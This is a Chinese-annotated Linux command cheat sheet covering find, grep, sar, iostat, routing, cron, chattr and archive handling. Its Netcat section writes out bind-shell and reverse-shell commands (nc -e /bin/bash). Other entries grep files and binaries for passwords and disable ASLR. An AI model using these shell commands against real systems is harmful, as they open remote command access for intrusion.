common operations and commands
================
* **一个命令的输出作为领一个命令的输入**：
    ```
    io_ftds_status show -p $(ps -ef|grep processName|grep -v grep|awk '{print $2}')
    ```
### find
  * 搜索特定类型文件内容，输出到文本文件
    ```
    find . -name '*.sh'|xargs grep -n 'passw' > searchResult_0.txt
    find . -name '*.sh' -exec grep -nH 'passw' {} \; > searchResult_1.txt
    ```
  * 按日期时间过滤删除文件
    ```
    删除2天之前的修改过的所有文件
    find ./ * -mtime +2 -exec rm {} \;

    删除2天之前一天内修改过的文件
    find ./ * -mtime 2 -exec rm {} \;

    删除2天之内的修改过的文件
    find ./ * -mtime -2 -type f -exec rm {} \;

    _删除120分钟之前修改过的文件_
    find ./ -mmin +120 -type f | xargs rm -rf
    ```
  * 搜索目录中排除/proc路径全局可写文件，并显示出来
    ```
    find / -path /proc -prune -o -type f -perm -0002 -exec ls -lh {} \;
    ```
  * 在根目录中排除/proc和/sys，搜索全局可写的目录
    ```
    find / \( -path /proc -o -path /sys \) -prune -o -type d -perm /o=w -print
    ```
### grep
  * 搜索当前目录二进制文件的内容
    ```
    grep -irnH --binary-file=text "passwd" ./
    grep -i -r -n -H -a "password" ./
    strings binaryFile | grep 'passwd='
    ```
  * OR Operator
    ```
    egrep 'pattern1|pattern2' filename
    grep 'pattern1 \| pattern2' filename
    grep -E 'pattern1 \| pattern2' filename
    grep -e pattern1 -e pattern2 filename
    ```
  * AND Operator
    ```
    grep -E 'pattern1.*pattern2|pattern2.*pattern1' filename
    grep -E 'pattern1' filename | grep -E 'pattern2'
    ```
  * NOT Operator
    ```
    grep -v 'pattern1' filename
    ```
  * Context Line Control/匹配行的前后
    ```
    搜索匹配的pattern行及后2行
    grep -A 2 'pattern' filename
    
    搜索匹配的pattern行及前2行
    grep -B 2 'pattern1' filename
    
    搜索匹配的pattern行及前后2行
    grep -C 2 'pattern' filename
    grep -C2 'pattern' filename
    grep -2 'pattern' filename
    grep --context=2 'pattern' filename
    ```
  * [15 Practical Grep Command Examples In Linux / UNIX](https://www.thegeekstuff.com/2009/03/15-practical-unix-grep-command-examples/)
### Linux/UNIX性能统计工具Sar(Sysstat)/iostat：
#### sar ####
    ```
    查看CPU使用率（每隔1s打印一次）
    sar -u ALL 1

    查看CPU每个核使用率（负载）
    sar -P ALL 1

    查看Memory使用率（负载）
    sar -r 1

    查看network使用率（负载）
    sar -n DEV 1
#### iostat ####
    ```
    查看TPS和吞吐量信息(磁盘读写速度单位为KB)，数据显示每隔1秒刷新一次，统计10次
    iostat -d -k 1 10
    
    查看TPS和吞吐量信息(磁盘读写速度单位为MB)，数据显示每隔2秒刷新一次
    iostat -d -m 2
    
    查看块设备使用率（%util）、响应时间（await） iostat -c 1 10 #查看cpu状态
    iostat -d -x -k 1 10
### ip/route命令：
    ```
    查询路由
    # route
    # route -n
    # ip route show
    # ip route list

    添加路由
    # route add default gw 192.168.1.254 eth0
    # ip route add 192.168.1.0/24 dev eth0

    删除路由
    ip route del 172.0.0.0/8
    
    路由添加持久化
    RHEL/CentOS/Fedora Linux
    1. Edit /etc/sysconfig/network and set default gateway IP address:
    ## setup default gateway ##
    GATEWAY=192.168.1.254
    
    2. add additional static route for eth1 by editing /etc/sysconfig/network-scripts/route-eth0 file as follows:
    10.0.0.0/8 via 10.10.29.65 dev eth1
    
    Debian / Ubuntu Linux
    1. Edit /etc/network/interfaces file, enter:
    up route add -net 192.168.1.0 netmask 255.255.255.0 gw 192.168.1.254
    
    Generic method on Linux
    Edit /etc/rc.d/rc.local or /etc/rc.local, enter：
    /sbin/ip route add 192.168.1.0/24 dev eth0

    添加虚拟网络命名空间，并在虚拟网络中调用bash
    ip netns add net0
    ip netns exec net0 bash
    ```
### Netcat(nc)命令：
    ```
    1、Creating a shell
       Remote machine:
         nc -l -p 8088 -e /usr/bin/bash
       Local machine:
         nc remote_machine 8088

    2、Creating a reverse shell
       Local machine:
         nc -l -p 8088
       Remote machine:
         nc -e /bin/bash local_machine 8088
    ```
### 循环执行shell命令：
    
    **while : ;do \<command\>; done;**
    ```
    每隔1s查询一下process_name进程，直到输入Ctrl+c才停止
    while : ; do ps -ef|grep process_name|grep -v grep; sleep 1; done;
    ```
### 生成全二进制1的文件：

    **dd if=/dev/zero bs=1 count=1024 | tr "\000" "\377" > foo**
    ```
    利用dd命令生成全0的1k数据，然后用tr替换功能成全1的FF数据，写入文件
    ```
### 跟踪可执行ELF文件程序的系统调用：

    **ltrace /usr/bin/id**  
    ```
    strace - trace system calls and signals  
    ltrace - A library call tracer
    ```
### 关闭ASLR的方法：

    **setarch x86_64 -R program_bin**  
    ```
    在x86_64架构下，利用setarch工具关闭program_bin的地址随机功能  
    Linux supports different execution domains (aka personalities ) for each process.
    ```
### 进程树pstree的用法：

    **pstree -npu -al 2244**  
    ```
    sshd,2244
    `-sshd,2263,scz
      `-bash,2264
          `-vi,2341 some.txt
    ```
    **pstree -H \`pidof -s vi\` -npu**  
    ```
    systemd(1)-+-systemd-journal(223)
           ...
           |-sshd(651)-+-sshd(1185)-+-bash(1204)
           |           |            `-bash(2271)---pstree(2401)
           |           |-sshd(2244)---sshd(2263,scz)---bash(2264)---vi(2341)
           |           `-sshd(2342)---sshd(2349,scz)---bash(2350)
           ...
    ```
### chattr和lsattr的用法：

    [Linux chattr and lsattr commands](https://www.computerhope.com/unix/chattr.htm)

    [Manage file and directory attributes using chattr and lsattr command](https://www.linuxtechi.com/file-directory-attributes-in-linux-using-chattr-lsattr-command/)

    **Make files immutable(不可更改)**  
    ```
    sudo chattr +i immutable && lsattr immutable
    ```
    **Make files append-only**  
    ```
    sudo chattr +a appendonly && lsattr appendonly
    ```
### tree的用法：打印树状目录结构：

    **tree -apgu --dirsfirst**  
    ```
    .
    ├── [drwx------ root     root    ]  .ssh
    │   ├── [-rw------- root     root    ]  authorized_keys
    │   └── [-rw-r--r-- root     root    ]  known_hosts
    ├── [-rw------- root     root    ]  .history
    ├── [-rw------- root     root    ]  .lesshst
    ├── [-rw------- root     root    ]  .vimrc
    ```
### crontab的用法：
  * 查询指定用户的定时任务
    ```    
    crontab -u root -l
    ```
  * 编辑当前用户的定时任务
    ```    
    crontab -e
    ```
  * 用户级任务调度文件/var/spool/cron/root示例
    ```
    分钟 小时 日 月 星期 运行的命令
    * * * * * myCommand             // 每1分钟执行一次
    3,15 * * * * myCommand          // 每小时的第3和第15分钟执行
    3,15 8-11 * * * myCommand       // 在上午8点到11点的第3和第15分钟执行
    3,15 8-11 */2  *  * myCommand   // 每隔两天的上午8点到11点的第3和第15分钟执行
    3,15 8-11 * * 1 myCommand       // 每周一上午8点到11点的第3和第15分钟执行
    30 21 * * * myCommand           // 每晚的21:30执行
    10 1 * * 6,0 myCommand          // 每周六、周日的1 : 10执行
    ```
  * 忽略邮件日志
    ```
    每条任务调度执行完毕，系统都会将任务输出信息通过电子邮件的形式发送给当前系统用户，这样日积月累，
    日志信息会非常大，可能会影响系统的正常运行，因此，将每条任务进行重定向处理非常重要。
    0 */3 * * * /usr/local/apache2/apachectl restart >/dev/null 2>&1
    ```
  * cron相关文件
    ```
    守护进程：/usr/sbin/crond or /usr/sbin/cron
    日志文件：/var/log/cron
    用户级任务调度目录：/var/spool/cron/
    系统级任务调度文件：/etc/crontab
    ```
  * 系统启动时自动执行一次命令(/etc/crontab)
    ```
    @reboot    root    myCommand > /dev/null 2>&1
    ```
### ipcs 显示进程间通信工具的信息
  * 显示消息队列、共享内存和信号量的信息   
    ```   
    ipcs -a     //显示三类所有信息
    ```
  * 系统IPC参数查询
    ```
    ipcs -l
    ```
  * 修改IPC系统参数
    ```
    vi /etc/sysctl.conf
    sysctl -p
    ```
### urandom & tr & head
  * 生成64个长度的随机字符串
    ```
    echo $(head /dev/urandom | tr -dc A-Za-z0-9 | head -c 64)
    ```
### rpm2cpio & cpio & rpm 
  * 当前目录解压rpm安装包
    ```
    rpm2cpio ./example-1.1-1.x86_64.rpm | cpio -idmv
    ```
### 解压及拆包命令
  * 解压后缀名为 .tar.gz 的文件并删除
    ```   
    find ./ -name '*.tar.gz' | while read tgzf; do tar -xvz -f ${tgzf} > /dev/null; rm -f ${tgzf}; done
    ```
  * 解压后缀名为 .zip 的文件并删除
    ```
    find ./ -name '*.zip' | while read zipf; do unzip -o ${zipf} > /dev/null; rm -f ${zipf}; done
    ```
  * 解压后缀名为 .rpm 的文件并删除
    ```
    find ./ -name '*.rpm' | while read tmprpm; do rpm2cpio ${tmprpm} | cpio -dimv > /dev/null; rm -f ${tmprpm}; done
    ```
### ps
  * CMD/args 包含在方括号中，如果COMMAND包含在方括号中，则表示是内核进程
  * Sometimes the process args will be unavailable; when this happens, ps will instead print the executable name in brackets
    ```   
    #ps -ef | more 
    UID        PID PPID  C STIME TTY          TIME CMD
    root         1    0  0 17:00 ?        00:00:02 /sbin/init
    root         2    0  0 17:00 ?        00:00:00 [kthreadd]
    ```
